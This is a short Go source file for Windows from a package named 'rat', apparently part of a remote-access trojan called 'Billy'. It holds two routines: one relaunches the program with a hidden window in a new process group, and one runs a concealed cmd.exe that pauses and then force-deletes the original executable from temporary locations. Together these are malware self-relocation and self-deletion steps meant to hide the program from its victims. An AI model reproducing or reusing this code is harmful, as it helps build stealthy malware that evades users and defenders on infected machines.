//go:build windows

package rat

import (
	"Billy/agent/internal/pathutil"
	"fmt"
	"os/exec"

	"golang.org/x/sys/windows"
)

func relaunch(path string) error {
	cmd := exec.Command(path)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	return cmd.Start()
}

func cleanupOriginal(originalPath string) error {
	if !pathutil.IsEphemeral(originalPath) {
		return nil
	}

	delCmd := fmt.Sprintf("ping 127.0.0.1 -n 3 > nul & del /F /Q \"%s\"", originalPath)
	cmd := exec.Command("cmd.exe", "/C", delCmd)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	return cmd.Start()
}
